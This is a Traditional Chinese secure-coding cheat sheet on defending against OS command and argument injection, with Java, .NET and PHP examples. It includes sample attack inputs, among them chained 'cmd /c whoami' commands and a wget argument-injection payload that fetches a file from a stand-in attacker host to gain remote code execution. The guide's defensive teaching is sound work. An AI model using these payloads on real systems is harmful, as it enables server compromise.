# 作業系統指令注入防禦 Cheat Sheet

## 簡介

指令注入（Command injection，或稱 OS Command Injection）是一種注入類型：當軟體使用受外部影響的輸入來建構系統指令，卻沒有正確中和輸入中可能改變原先預期指令的特殊元素時，就會發生。

例如，如果提供的值是：

``` shell
calc
```

在 Windows 命令提示字元中輸入時，會顯示應用程式 *計算機（Calculator）*。

然而，如果提供的值被竄改，現在變成：

``` shell
calc & echo "test"
```

執行時，它會改變原先預期值的意義。

現在，*計算機*應用程式與值 *test* 都會被顯示：

![CommandInjection](../assets/OS_Command_Injection_Defense_Cheat_Sheet_CmdInjection.png)

如果被入侵的程序沒有遵循最小權限原則，使攻擊者控制的指令最終以特殊的系統權限執行，問題就會更加嚴重，造成的損害也會更大。

### 參數注入

每一個 OS 指令注入同時也是參數注入（Argument Injection）。在這類攻擊中，使用者輸入可以在執行特定指令時被當作參數傳入。

例如，如果使用者輸入經過跳脫函式處理，以跳脫 `&`、`|`、`;` 等特定字元。

```php

system("curl " . escape($url));
```

這會防止攻擊者執行其他指令。

然而，如果攻擊者控制的字串包含 `curl` 指令的額外參數：

```php

system("curl " . escape("--help"))
```

現在當上述程式碼執行時，它會顯示 `curl --help` 的輸出。

視所使用的系統指令而定，參數注入攻擊的影響範圍可能從**資訊洩漏**到嚴重的**遠端程式碼執行**。

## 主要防禦

### 防禦選項 1：避免直接呼叫 OS 指令

主要的防禦是避免直接呼叫 OS 指令。內建的函式庫函式是 OS 指令很好的替代方案，因為它們無法被操縱去執行其原本設計目的以外的工作。

例如，使用 `mkdir()`，而不是 `system("mkdir /dir_name")`。

如果你使用的語言有可用的函式庫或 API，這就是首選的方法。

### 防禦選項 2：針對各個 OS，跳脫加入 OS 指令的值

範例請參閱 PHP 中的 [escapeshellarg()](https://www.php.net/manual/en/function.escapeshellarg.php)。

`escapeshellarg()` 會用單引號包住使用者輸入，所以如果格式錯誤的使用者輸入類似 `& echo "hello"`，最終輸出會像 `calc '& echo "hello"'`，它會被解析為指令 `calc` 的單一參數。

即使 `escapeshellarg()` 能防止 OS 指令注入，攻擊者仍然可以傳遞單一參數給該指令。

### 防禦選項 3：參數化搭配輸入驗證

如果無法避免呼叫包含使用者提供值的系統指令，軟體中應使用以下兩層防禦來防止攻擊：

#### 第 1 層

**參數化：** 如果可用，使用能自動強制資料與指令分離的結構化機制。這些機制可協助提供相關的引號與編碼。

#### 第 2 層

**輸入驗證：** 指令的值與相關參數都應被驗證。對實際指令及其參數的驗證程度有所不同：

- 就所使用的**指令**而言，必須對照允許的指令清單進行驗證。
- 就這些指令所使用的**參數**而言，應使用以下選項進行驗證：
    - **正向或允許清單（allowlist）輸入驗證**：明確定義哪些參數是被允許的。
    - **允許清單正規表示式**：定義一份良好、允許的字元清單以及字串的最大長度。請確保 `Note A` 中所指定的 metacharacter 等字元與空白字元不是正規表示式的一部分。例如，下列正規表示式只允許小寫字母與數字，且不含 metacharacter。長度也被限制為 3 到 10 個字元：`^[a-z0-9]{3,10}$`
- 對於支援的指令，使用 `--` 來結束選項解析。在 [curl](https://curl.se/docs/manpage.html#OPTIONS) 中，後面的參數仍然是 URL 運算元：`--` 並不會阻止額外的傳輸。請使用程序 API 傳入剛好一個已驗證的 URL 作為一個參數，並以 `--globoff` 停用 curl 的 [URL globbing](https://curl.se/docs/manpage.html#GLOBBING)。不要把未加引號的值插入 shell 指令中。參數分離並不會驗證目的地；請套用 [SSRF 防護](Server_Side_Request_Forgery_Prevention_Cheat_Sheet.md)。

**Note A：**

```text
& |  ; $ > < ` \ ! ' " ( )
```

## 額外防禦

除了主要防禦、參數化與輸入驗證之外，我們也建議採用所有這些額外防禦，以提供縱深防禦。

這些額外防禦包括：

- 應用程式應以完成必要工作所需的最低權限執行。
- 如果可能，建立權限受限的獨立帳號，且只用於單一工作。

## 程式碼範例

### Java

在 Java 中，請使用 [ProcessBuilder](https://docs.oracle.com/javase/8/docs/api/java/lang/ProcessBuilder.html)，且指令必須與其參數分開。

`Runtime.exec(String)` 因為容易出錯，已[自 Java 18 起被棄用](https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/lang/Runtime.html)：它只依空白字元將指令字串切分成多個權杖（token），所以含有空格的參數會被拆成多個權杖，這就是不受信任的輸入能加入額外參數的方式（請參閱[參數注入](#argument-injection)）。請改用 `ProcessBuilder` 或 `Runtime.exec(String[])`，將程式與每個參數以個別元素傳入。分開參數並不能取代驗證它們。

*關於 Java 的 `Runtime.exec(String)` 方法行為的注意事項：*

有許多網站會告訴你，Java 的 `Runtime.exec` 與 `C` 的 system 函式完全一樣。這並不正確。兩者都允許你叫用新的程式／程序。

然而，`C` 的 system 函式會把它的參數傳給 shell（`/bin/sh`）來解析，而 `Runtime.exec(String)` 則會嘗試把字串切成單字陣列，然後以陣列中的第一個單字作為要執行的程式，其餘單字作為參數。

**`Runtime.exec(String)` 在任何時候都不會嘗試叫用 shell，也不支援 shell metacharacter**。

關鍵差異在於，shell 所提供、可能被用來搞破壞的許多功能（使用 `&`、`&&`、`|`、`||` 等串接指令、重新導向輸入與輸出），最終都只會變成傳給第一個指令的一個參數，很可能造成語法錯誤，或被當作無效參數丟棄。

*用來測試上述說明的程式碼：*

``` java
String[] specialChars = new String[]{"&", "&&", "|", "||"};
String payload = "cmd /c whoami";
String cmdTemplate = "java -version %s " + payload;
String cmd;
Process p;
int returnCode;
for (String specialChar : specialChars) {
    cmd = String.format(cmdTemplate, specialChar);
    System.out.printf("#### TEST CMD: %s\n", cmd);
    p = Runtime.getRuntime().exec(cmd);
    returnCode = p.waitFor();
    System.out.printf("RC    : %s\n", returnCode);
    System.out.printf("OUT   :\n%s\n", IOUtils.toString(p.getInputStream(),
                      "utf-8"));
    System.out.printf("ERROR :\n%s\n", IOUtils.toString(p.getErrorStream(),
                      "utf-8"));
}
System.out.printf("#### TEST PAYLOAD ONLY: %s\n", payload);
p = Runtime.getRuntime().exec(payload);
returnCode = p.waitFor();
System.out.printf("RC    : %s\n", returnCode);
System.out.printf("OUT   :\n%s\n", IOUtils.toString(p.getInputStream(),
                  "utf-8"));
System.out.printf("ERROR :\n%s\n", IOUtils.toString(p.getErrorStream(),
                  "utf-8"));
```

*測試結果：*

```text
##### TEST CMD: java -version & cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version && cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version | cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST CMD: java -version || cmd /c whoami
RC    : 0
OUT   :

ERROR :
java version "1.8.0_31"

##### TEST PAYLOAD ONLY: cmd /c whoami
RC    : 0
OUT   :
mydomain\simpleuser

ERROR :
```

*不正確的用法：*

```java
ProcessBuilder b = new ProcessBuilder("C:\\DoStuff.exe -arg1 -arg2");
```

這會建立一個只有一個指令清單元素的 builder，而不是一個程式後面接兩個參數。[`ProcessBuilder`](https://docs.oracle.com/en/java/javase/21/docs/api/java.base/java/lang/ProcessBuilder.html) 以清單來表示可執行檔及其參數。這段程式碼片段並未啟動程序，也沒有示範 shell 指令注入。

*正確的用法：*

這個說明性範例會啟動一個修改過工作目錄的程序，並將可執行檔與每個參數分開傳入。請讓可執行檔與工作目錄保持受信任，並針對被叫用的程式驗證任何不受信任的參數。參數分離並不能取代[參數驗證](#layer-2)。

``` java
ProcessBuilder pb = new ProcessBuilder("TrustedCmd", "TrustedArg1", "TrustedArg2");

Map<String, String> env = pb.environment();

pb.directory(new File("TrustedDir"));

Process p = pb.start();
```

### .NET

- 如果必須啟動程序，請在 `FileName` 中使用固定的完整限定可執行檔路徑，並設定 [`UseShellExecute = false`](https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.processstartinfo.useshellexecute#remarks)。這會直接啟動該可執行檔；它不會驗證其參數。
- 在現代的 .NET 上，使用 [`ProcessStartInfo.ArgumentList`](https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.processstartinfo.argumentlist#remarks) 逐一加入每個參數。它會處理跳脫，但不受信任的輸入仍然是安全風險。請針對被呼叫程式允許的選項與運算元（例如允許的路徑或目的地）驗證每個值。
- 不要把不受信任的輸入傳給 `cmd.exe`、`powershell.exe` 或 `sh -c` 等指令直譯器。
- .NET Framework 沒有 `ArgumentList`。避免以不受信任的輸入建構 `Arguments`；如有必要，請將值限制在不需要加引號的、針對特定指令的允許清單內。[`Arguments` 的解析](https://learn.microsoft.com/en-us/dotnet/api/system.diagnostics.processstartinfo.arguments#remarks)取決於目標程式與平台。

### PHP

當你必須把使用者輸入傳給 shell 時，PHP 提供兩個輔助函式：`escapeshellarg()` 與 `escapeshellcmd()`。

`escapeshellarg()`：確保使用者只能傳遞一個參數給指令，無法新增額外參數，也無法執行不同的指令。

`escapeshellcmd()`：確保使用者只能執行預期的指令，可以傳遞不限數量的參數，但無法執行其他指令。

處理使用者輸入時，永遠建議使用 `escapeshellarg()` 而非 `escapeshellcmd()`。

例如，考慮這段搭配 `escapeshellcmd()` 使用 `wget` 的程式碼：

```php
$url = $_GET['url'];
$command = 'wget --directory-prefix=..\temp ' . $url;
system(escapeshellcmd($command));
```

如果使用者提供：

```text
http://victim.com/download.php?url=--directory-prefix=. http://attacker.com/malicious.php
```

`escapeshellcmd()` 仍會允許這個額外參數，這表示攻擊者可以覆寫原本的 `--directory-prefix` 選項，將檔案儲存在目前目錄中，進而在伺服器上達成遠端指令執行。

安全的做法是使用 `escapeshellarg()`，讓 URL 被視為單一參數：

```php
$url = $_GET['url'];
$command = 'wget --directory-prefix=..\temp ' . escapeshellarg($url);
system($command);
```

現在惡意輸入會變成：

```text
wget --directory-prefix=..\temp '--directory-prefix=. http://attacker.com/malicious.php'
```

在這裡，第二個 `--directory-prefix` 是被引號包住的字串的一部分，不是真正的選項，所以攻擊失敗。

此外，遵循以下建議是良好的安全實務：

- **將指令寫死**：絕不允許使用者選擇要執行哪個可執行檔。
- **將選項寫死**：必要的旗標（例如 `--directory-prefix`）應放在程式碼中，而不是使用者輸入中。
- **盡可能驗證並限制輸入**：套用嚴格的驗證規則、白名單與格式檢查，以縮小攻擊面。

## 參考資料

- [SEI CERT C: Do not call system()](https://cmu-sei.github.io/secure-coding-standards/sei-cert-c-coding-standard/rules/environment-env/env33-c/)
- [CWE-77: Command Injection](https://cwe.mitre.org/data/definitions/77.html)
